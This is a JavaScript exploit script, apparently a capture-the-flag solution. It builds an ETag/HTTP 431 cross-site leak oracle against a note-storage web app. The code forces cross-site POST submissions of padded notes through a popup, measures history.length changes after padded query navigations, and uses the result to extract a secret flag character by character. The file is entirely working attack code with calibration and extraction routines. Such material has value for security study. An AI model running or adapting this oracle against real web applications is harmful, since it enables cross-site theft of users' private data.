// Wide-note ETag/431 oracle (blog.arkark.dev etag-length-leak style, wide-note variant).
(function (root) {
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  function chunk(a, n) { const arr = Array.from(a); const o = []; for (let i = 0; i < arr.length; i += n) o.push(arr.slice(i, i + n)); return o; }

  function makeOracle(cfg) {
    const {
      vault, alphabet, order,
      getPopup, log = () => {},
      navWait = 250, backWait = 120, settle = 60, injectWait = 150,
      templateLen = 1736, liOverhead = 25, target = 2359, // target = miss body - templateLen
    } = cfg;

    let L = null, qlen = 1;
    const notes = [];

    async function measure(q, pad, w) {
      w = w || getPopup();
      if (w.history.length > 44) { try { w.close(); } catch (e) {} await sleep(120); w = getPopup(); await sleep(120); }
      const url = vault + '/?query=' + encodeURIComponent(q) + '&pad=' + 'P'.repeat(pad) + '&r=' + Math.random().toString(36).slice(2, 8).padEnd(6, 'x');
      w.location = 'about:blank'; await sleep(settle);
      const h0 = w.history.length;
      w.location = url; await sleep(navWait);
      w.location = url; await sleep(navWait);
      w.location = 'about:blank'; await sleep(backWait);
      return w.history.length - h0;
    }

    async function calibrate() {
      const w = getPopup();
      let lo = 14000, hi = 16800;
      const d0 = await measure('~', lo, w);
      if (d0 !== 3) { lo = 15000; hi = 16500; }
      while (hi - lo > 1) {
        const mid = (lo + hi) >> 1;
        const d = await measure('~', mid, w);
        if (d === 3) lo = mid; else hi = mid;
      }
      L = lo; qlen = 1;
      log('calibrated L=' + L);
      return L;
    }

    async function calibrateFast(estimate) {
      const w = getPopup();
      let L0 = estimate || 15801;
      let d = await measure('~', L0, w);
      let guard = 0;
      while (d === 2 && guard++ < 40) { L0--; d = await measure('~', L0, w); }
      guard = 0;
      while (d === 3 && guard++ < 40) {
        const d2 = await measure('~', L0 + 1, w);
        if (d2 !== 3) break;
        L0++; d = d2;
      }
      L = L0; qlen = 1;
      log('calibratedFast L=' + L);
      return L;
    }

    async function inject(note) {
      const w = getPopup();
      w.location = 'about:blank'; await sleep(25);
      const d = w.document;
      d.open();
      d.write('<!doctype html><form method="POST" action="' + vault + '/new"><input name="note" value="' +
        note.replace(/&/g, '&amp;').replace(/"/g, '&quot;') + '"></form>');
      d.close();
      d.forms[0].submit();
      await sleep(injectWait);
      try { w.location = 'about:blank'; } catch (e) {}
      notes.push(note);
    }

    function sumFor(q) {
      let s = 0;
      for (const n of notes) if (n.includes(q)) s += n.length + liOverhead;
      return s;
    }

    async function test(q) {
      const w = getPopup();
      const pad = L - (q.length - qlen);
      let d = await measure(q, pad, w);
      if (d !== 2 && d !== 3) { await sleep(120); d = await measure(q, pad, w); }
      return d;
    }

    // Inject 3 wide notes covering every candidate prefix+c (all must match all 3 notes).
    async function prepare(prefix, cands) {
      const per = prefix.length + 1;
      const wideMax = 1000; // leave room inside 1024
      const G = Math.max(1, Math.floor(wideMax / per));
      const groups = chunk(cands, G);
      for (const g of groups) {
        const wide = g.map((c) => prefix + c).join('');
        if (wide.length > 1024) { log('wide too long ' + wide.length); continue; }
        // figure out how much the old notes already contribute for these queries
        const q0 = prefix + g[0];
        const oldSum = sumFor(q0);
        if (oldSum === target) { log('already q=' + q0.slice(-8)); continue; }
        let need = target - oldSum;             // total len+25 we still need from 3 notes
        if (need < 3 * (wide.length + liOverhead)) { log('no room q=' + q0.slice(-8) + ' old=' + oldSum + ' need=' + need); continue; }
        let lens = [0, 0, 0];
        let rem = need - 3 * liOverhead;        // sum of note lengths
        for (let i = 0; i < 2; i++) { lens[i] = Math.min(1024, Math.floor((rem - wide.length) / (3 - i)) + wide.length); rem -= lens[i]; }
        lens[2] = rem;
        if (lens[2] < wide.length || lens[2] > 1024) { log('bad lens ' + lens.join(',')); continue; }
        for (const l of lens) await inject(wide + '*'.repeat(l - wide.length));
      }
      return groups.length;
    }

    async function extract(prefix, maxLen) {
      let p = prefix;
      const trace = [];
      for (let i = 0; i < maxLen; i++) {
        await prepare(p, order);
        let hit = null;
        for (const c of order) {
          const q = p + c;
          const s = sumFor(q);
          if (s !== target) { trace.push([q.length, c, 'sum' + s]); continue; }
          const d = await test(q);
          trace.push([q.length, c, d]);
          if (d === 2) { hit = c; break; }
        }
        log('pos ' + i + ' ' + p + ' -> ' + hit + ' (sum=' + (hit ? sumFor(p + hit) : '-') + ')');
        if (!hit) break;
        p += hit;
        if (hit === '}') break;
      }
      return p;
    }

    return { calibrate, calibrateFast, prepare, test, inject, extract, notes: () => notes, sumFor, setPad: (l, q) => { L = l; qlen = q || 1; } };
  }

  root.GWOracle2 = { makeOracle, sleep };
})(typeof window !== 'undefined' ? window : globalThis);
